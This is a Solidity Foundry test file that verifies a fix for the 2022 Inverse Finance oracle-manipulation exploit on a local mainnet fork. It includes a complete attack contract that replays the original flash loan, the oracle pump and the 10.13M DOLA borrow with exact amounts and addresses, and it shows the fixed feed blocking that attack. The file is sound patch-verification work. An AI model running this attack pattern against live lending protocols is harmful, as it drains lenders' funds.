// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Inverse Finance (June 2022) yvCurve-3Crypto oracle manipulation.
//
// The fix (patch/fix.diff): YVCrv3CryptoFeed.latestAnswer() prices one Curve tricrypto2 LP token as
// 3 * get_virtual_price() * cbrt(pUSDT * pBTC * pETH) (fair LP pricing with the same Chainlink feeds)
// instead of summing the pool's spot WBTC/WETH/USDT balanceOf(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and
// is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-06-InverseFinance_exp --match-path test/InverseFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external;
    function transfer(address, uint256) external;
}

interface IFeedLike {
    function latestAnswer() external view returns (uint256);
}

interface IAaveLendingPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface ICurveLike {
    function add_liquidity(uint256[3] calldata amounts, uint256 min_mint_amount) external;
    function deposit(uint256 amount, address recipient) external returns (uint256);
    function exchange(address pool, address from, address to, uint256 amount, uint256 expected, address receiver)
        external
        returns (uint256);
    function remove_liquidity_one_coin(uint256 tokenAmount, int128 i, uint256 minAmount) external;
}

interface ICTokenLike {
    function mint(uint256) external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
    function getCash() external view returns (uint256);
}

interface IComptrollerLike {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
    function getAccountLiquidity(address) external view returns (uint256, uint256, uint256);
}

address constant FEED = 0xE8b3bC58774857732C6C1147BFc9B9e5Fb6F427C; // YVCrv3CryptoFeed (patched)
IERC20Like constant WBTC = IERC20Like(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
IERC20Like constant USDT = IERC20Like(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20Like constant DOLA = IERC20Like(0x865377367054516e17014CcdED1e7d814EDC9ce4);
IERC20Like constant CRV3CRYPTO_LP = IERC20Like(0xc4AD29ba4B3c580e6D59105FFf484999997675Ff);
IERC20Like constant CRV3 = IERC20Like(0x6c3F90f043a72FA612cbac8115EE7e52BDe6E490);
IAaveLendingPool constant AAVE = IAaveLendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
ICurveLike constant TRICRYPTO2 = ICurveLike(0xD51a44d3FaE010294C616388b506AcdA1bfAAE46);
ICurveLike constant YV_CURVE_3CRYPTO = ICurveLike(0xE537B5cc158EB71037D4125BDD7538421981E6AA);
ICurveLike constant CURVE_REGISTRY = ICurveLike(0x8e764bE4288B842791989DB5b8ec067279829809);
address constant DOLA3POOL3CRV = 0xAA5A67c256e27A5d80712c51971408db3370927D;
ICurveLike constant CURVE_3POOL = ICurveLike(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);
ICTokenLike constant AN_YV_CRV3CRYPTO = ICTokenLike(0x1429a930ec3bcf5Aa32EF298ccc5aB09836EF587);
ICTokenLike constant AN_DOLA = ICTokenLike(0x7Fcb7DAC61eE35b3D4a51117A7c58D53f0a8a670);
IComptrollerLike constant UNITROLLER = IComptrollerLike(0x4dCf7407AE5C07f8681e1659f626E114A7667339);

uint256 constant PUMP_WBTC = 2_677_500_000_000; // 2,677.5 WBTC swapped WBTC -> USDT to pump the oracle
uint256 constant BORROW_DOLA = 10_133_949_192_393_802_606_886_848; // 10,133,949 DOLA

/// The DeFiHackLabs attack from test/InverseFinance_exp.sol (run inline there), moved into its own
/// contract so it can run against both versions. Same flash loan, same amounts, same call order.
contract InverseFinanceAttacker {
    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(WBTC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 2_700_000_000_000; // 27,000 WBTC
        uint256[] memory modes = new uint256[](1);
        AAVE.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
        WBTC.transfer(msg.sender, WBTC.balanceOf(address(this)));
    }

    function executeOperation(address[] memory, uint256[] memory, uint256[] memory, address, bytes memory)
        external
        returns (bool)
    {
        WBTC.approve(address(TRICRYPTO2), type(uint256).max);
        WBTC.approve(address(CURVE_REGISTRY), type(uint256).max);
        USDT.approve(address(CURVE_REGISTRY), type(uint256).max);
        DOLA.approve(address(CURVE_REGISTRY), type(uint256).max);
        CRV3CRYPTO_LP.approve(address(YV_CURVE_3CRYPTO), type(uint256).max);

        TRICRYPTO2.add_liquidity([uint256(0), 22_500_000_000, 0], 0);
        YV_CURVE_3CRYPTO.deposit(5_375_596_969_399_930_881_565, address(this));
        IERC20Like(address(YV_CURVE_3CRYPTO)).approve(address(AN_YV_CRV3CRYPTO), type(uint256).max);
        AN_YV_CRV3CRYPTO.mint(4_906_754_677_503_974_414_310);
        address[] memory toEnter = new address[](1);
        toEnter[0] = address(AN_YV_CRV3CRYPTO);
        UNITROLLER.enterMarkets(toEnter);

        // pump the oracle, borrow against it, unwind
        CURVE_REGISTRY.exchange(address(TRICRYPTO2), address(WBTC), address(USDT), PUMP_WBTC, 0, address(this));
        AN_DOLA.borrow(BORROW_DOLA);
        CURVE_REGISTRY.exchange(address(TRICRYPTO2), address(USDT), address(WBTC), 75_403_376_186_072, 0, address(this));
        CURVE_REGISTRY.exchange(DOLA3POOL3CRV, address(DOLA), address(CRV3), BORROW_DOLA, 0, address(this));
        CURVE_3POOL.remove_liquidity_one_coin(9_881_355_040_729_892_287_779_421, 2, 0);
        CURVE_REGISTRY.exchange(address(TRICRYPTO2), address(USDT), address(WBTC), 10_000_000_000_000, 0, address(this));
        WBTC.approve(address(AAVE), 2_702_430_000_000);
        return true;
    }
}

contract InverseFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe8b3bc58774857732c6c1147bfc9b9e5fb6f427c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_972_418);
        vm.label(FEED, "YVCrv3CryptoFeed");
        vm.label(address(AN_DOLA), "anDola");
        vm.label(address(AN_YV_CRV3CRYPTO), "anYvCrv3Crypto");
    }

    function _applyPatch() internal {
        vm.etch(FEED, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _price() internal view returns (uint256) {
        return IFeedLike(FEED).latestAnswer();
    }

    /// Swap 2,677.5 WBTC -> USDT through tricrypto2 (the attack's manipulation step) from this test.
    function _pump() internal {
        deal(address(WBTC), address(this), PUMP_WBTC);
        WBTC.approve(address(CURVE_REGISTRY), type(uint256).max);
        CURVE_REGISTRY.exchange(address(TRICRYPTO2), address(WBTC), address(USDT), PUMP_WBTC, 0, address(this));
    }

    /// Control: on the original feed the attack nets ~53.24 WBTC and draws 10.13M DOLA from anDola.
    function test_vulnerable_exploitDrainsDola() public {
        address attacker = makeAddr("attacker");
        uint256 dolaCashBefore = AN_DOLA.getCash();
        InverseFinanceAttacker exploit = new InverseFinanceAttacker();
        vm.prank(attacker);
        exploit.run();
        emit log_named_decimal_uint("vulnerable: attacker WBTC profit", WBTC.balanceOf(attacker), 8);
        emit log_named_decimal_uint("vulnerable: anDola cash lost", dolaCashBefore - AN_DOLA.getCash(), 18);
        emit log_named_decimal_uint("vulnerable: unpaid DOLA debt", AN_DOLA.borrowBalanceStored(address(exploit)), 18);
        assertEq(WBTC.balanceOf(attacker), 5_324_524_305, "attacker keeps ~53.24 WBTC");
        assertEq(dolaCashBefore - AN_DOLA.getCash(), BORROW_DOLA, "anDola lent 10.13M DOLA");
    }

    /// Control: on the original feed the attack's swap lifts the reported price ~2.89x.
    function test_vulnerable_swapInflatesPrice() public {
        uint256 before = _price();
        _pump();
        uint256 afterPump = _price();
        emit log_named_decimal_uint("vulnerable: price before swap", before, 18);
        emit log_named_decimal_uint("vulnerable: price after swap", afterPump, 18);
        assertGt(afterPump, (before * 28) / 10, "swap inflates the spot-balance price > 2.8x");
    }

    /// The patched feed: the same attack's borrow is refused, so the transaction reverts and anDola keeps its DOLA.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        uint256 dolaCashBefore = AN_DOLA.getCash();
        uint256 attackerWbtcBefore = WBTC.balanceOf(attacker);
        InverseFinanceAttacker exploit = new InverseFinanceAttacker();
        vm.prank(attacker);
        // anDola.borrow() now returns COMPTROLLER_REJECTION / INSUFFICIENT_LIQUIDITY instead of lending, so the
        // exploit later tries to sell 10.13M DOLA it never received and DOLA's transferFrom reverts.
        vm.expectRevert(bytes("SafeMath: subtraction underflow"));
        exploit.run();
        emit log_named_decimal_uint("patched: anDola cash before", dolaCashBefore, 18);
        emit log_named_decimal_uint("patched: anDola cash after", AN_DOLA.getCash(), 18);
        assertEq(AN_DOLA.getCash(), dolaCashBefore, "anDola keeps all its DOLA");
        assertEq(AN_DOLA.borrowBalanceStored(address(exploit)), 0, "no DOLA debt created");
        assertEq(WBTC.balanceOf(attacker), attackerWbtcBefore, "attacker gains no WBTC");
    }

    /// The patched feed ignores the swap: the same 2,677.5 WBTC dump moves its price by well under 1%,
    /// and its honest price is close to the original feed's honest 979.94.
    function test_patched_swapDoesNotMovePrice() public {
        uint256 originalHonest = _price();
        _applyPatch();
        uint256 before = _price();
        _pump();
        uint256 afterPump = _price();
        emit log_named_decimal_uint("original feed, honest price", originalHonest, 18);
        emit log_named_decimal_uint("patched: price before swap", before, 18);
        emit log_named_decimal_uint("patched: price after swap", afterPump, 18);
        assertApproxEqRel(before, originalHonest, 0.02e18, "honest price within 2% of the original feed");
        assertApproxEqRel(afterPump, before, 0.01e18, "swap moves the patched price < 1%");
    }

    /// The patch keeps the market working: a depositor with the attacker's exact 225 WBTC position can borrow
    /// DOLA up to its collateral's fair value, and not beyond it, and a pool swap does not change that.
    function test_patched_honestBorrowStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(WBTC), user, 225 * 1e8);
        vm.startPrank(user);
        WBTC.approve(address(TRICRYPTO2), type(uint256).max);
        TRICRYPTO2.add_liquidity([uint256(0), 225 * 1e8, 0], 0);
        CRV3CRYPTO_LP.approve(address(YV_CURVE_3CRYPTO), type(uint256).max);
        YV_CURVE_3CRYPTO.deposit(CRV3CRYPTO_LP.balanceOf(user), user);
        uint256 shares = IERC20Like(address(YV_CURVE_3CRYPTO)).balanceOf(user);
        IERC20Like(address(YV_CURVE_3CRYPTO)).approve(address(AN_YV_CRV3CRYPTO), type(uint256).max);
        assertEq(AN_YV_CRV3CRYPTO.mint(shares), 0, "mint succeeds");
        address[] memory toEnter = new address[](1);
        toEnter[0] = address(AN_YV_CRV3CRYPTO);
        UNITROLLER.enterMarkets(toEnter);

        vm.stopPrank();

        (, uint256 liquidity,) = UNITROLLER.getAccountLiquidity(user);
        emit log_named_decimal_uint("patched: borrowing power of a 225 WBTC position (USD)", liquidity, 18);
        assertGt(liquidity, 0, "collateral is valued");

        // the attack's 2,677.5 WBTC dump barely changes what this position may borrow
        _pump();
        (, uint256 liquidityAfterPump,) = UNITROLLER.getAccountLiquidity(user);
        emit log_named_decimal_uint("patched: borrowing power after the 2,677.5 WBTC dump", liquidityAfterPump, 18);
        assertApproxEqRel(liquidityAfterPump, liquidity, 0.01e18, "dump moves borrowing power < 1%");
        assertLt(liquidityAfterPump, BORROW_DOLA / 2, "far below the 10.13M DOLA the attack borrows");

        vm.startPrank(user);

        uint256 half = liquidity / 2; // DOLA is priced at ~$1
        assertEq(AN_DOLA.borrow(half), 0, "borrow within the limit succeeds");
        assertEq(DOLA.balanceOf(user), half, "user received the DOLA");
        assertGt(AN_DOLA.borrow(liquidity), 0, "borrow beyond the limit is rejected (error code)");
        assertEq(DOLA.balanceOf(user), half, "no extra DOLA");
        vm.stopPrank();
    }
}
